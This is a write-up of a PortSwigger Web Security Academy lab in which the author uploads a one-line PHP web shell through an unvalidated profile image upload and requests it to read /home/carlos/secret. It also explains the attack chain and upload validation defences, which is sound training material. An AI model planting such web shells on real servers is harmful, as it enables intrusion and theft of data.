## Lab

**PortSwigger Web Security Academy — File Upload**

**Lab:** Remote code execution via web shell upload

**Credentials:**

```text
Username: wiener
Password: peter
```

---

## Objective

The application contains a vulnerable image upload functionality.

The server does **not validate uploaded files** before storing them on the filesystem.

The goal is to:

1. Login as `wiener`.
    
2. Upload a PHP web shell through the profile image functionality.
    
3. Access the uploaded PHP file.
    
4. Use it to read:
    

```text
/home/carlos/secret
```

5. Submit the returned secret to solve the lab.
    

---

# 1. Initial Observation

After logging in with:

```text
wiener:peter
```

the account contains a **profile image upload** functionality.

Normally, the application expects an image such as:

```text
avatar.jpg
```

The important question is:

> Does the server actually validate that the uploaded file is an image?

---

# 2. Creating the Web Shell

I created a PHP file containing:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

### What does this code do?

`file_get_contents()` reads the contents of a file.

Therefore:

```php
file_get_contents('/home/carlos/secret')
```

reads Carlos's secret.

Then:

```php
echo
```

prints the contents into the HTTP response.

So when the PHP file is executed, the secret is returned directly.

---

# 3. Upload

I uploaded:

```text
shell.php
```

through the profile image upload functionality.

The application accepted the file even though it was a PHP file.

This indicates that the application does not properly validate the uploaded file type.

The uploaded file was stored as:

```text
avatars/shell.php
```

---

# 4. Accessing the Uploaded File

The application exposes uploaded files through:

```http
GET /files/avatars/shell.php HTTP/2
```

When requesting this URL, the server processes the PHP file.

The PHP code executes:

```php
file_get_contents('/home/carlos/secret')
```

and returns the contents of the secret file in the HTTP response.

---

# 5. Result

The response contained:

```text
[CARLOS_SECRET]
```

I copied the returned secret and submitted it using the **Submit solution** button in the lab banner.

The lab was successfully solved.

---

# 6. Vulnerability Chain

The complete attack chain was:

```text
Profile Image Upload
        ↓
No File Validation
        ↓
Upload shell.php
        ↓
Stored as avatars/shell.php
        ↓
Accessible through /files/avatars/shell.php
        ↓
PHP is executed by the server
        ↓
Read /home/carlos/secret
        ↓
Remote Code Execution
```

---

# 7. Why This Is RCE

The vulnerability is not simply:

```text
"PHP file upload is allowed"
```

The critical part is that the uploaded file is placed somewhere where the server **interprets it as PHP code**.

The important chain is:

```text
Attacker-controlled file
        +
Executable location
        +
Server-side interpreter
        =
Remote Code Execution
```

---

# 8. Key Takeaways

### File upload does not automatically mean RCE

Uploading:

```text
shell.php
```

is not enough.

We need to verify that:

```text
/uploads/shell.php
```

is actually executed by the server.

---

### Always inspect the uploaded file URL

After uploading a file, determine:

```text
Where is it stored?
What is its URL?
Can I access it directly?
How does the server respond?
```

In this lab:

```text
Upload:
avatars/shell.php
```

became:

```text
/files/avatars/shell.php
```

---

### Validation is the first security boundary

A secure application should validate uploads using multiple controls:

```text
Extension
   +
MIME type
   +
Magic bytes
   +
Actual file structure
   +
Safe storage location
```

But even strong validation is not enough if executable files can still be placed inside an executable directory.

---

# 9. Burp Request

The important request after discovering the uploaded file was:

```http
GET /files/avatars/shell.php HTTP/2
```

The response contained the secret because the server executed the PHP code.

---

# 10. Methodology

When testing a File Upload functionality, follow this flow:

```text
1. Find upload functionality
        ↓
2. Capture upload request
        ↓
3. Understand validation
        ↓
4. Test allowed file types
        ↓
5. Determine storage location
        ↓
6. Find uploaded file URL
        ↓
7. Check how the server serves the file
        ↓
8. Determine whether server-side execution is possible
        ↓
9. Prove impact safely
```

---

# 11. Lab Classification

```text
Category:
File Upload

Primary Vulnerability:
Unrestricted File Upload

Impact:
Remote Code Execution

Technique:
PHP Web Shell

Important Concept:
Executable uploaded files
```

---

# 12. Files This Lab Belongs To

This lab should primarily be reviewed under:

```text
File-Upload-File-Execution.md
```

It is also useful when studying:

```text
File-Upload-Validation-Bypass.md
```

because the application fails to enforce proper upload validation.

---

# 13. One-Line Summary

> **An unrestricted profile-image upload allowed a PHP web shell to be stored in an executable location, resulting in server-side code execution and disclosure of `/home/carlos/secret`.**